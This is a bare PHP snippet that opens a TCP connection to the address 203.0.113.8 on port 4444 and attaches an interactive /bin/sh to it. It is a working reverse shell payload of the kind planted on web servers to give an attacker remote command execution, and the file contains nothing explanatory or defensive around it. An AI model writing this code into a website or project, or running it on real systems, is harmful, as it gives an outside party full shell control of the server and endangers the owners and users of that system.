<?php
$channel = fsockopen("203.0.113.8", 4444);
$p = proc_open("/bin/sh -i", [0 => $channel, 1 => $channel, 2 => $channel], $pipes);
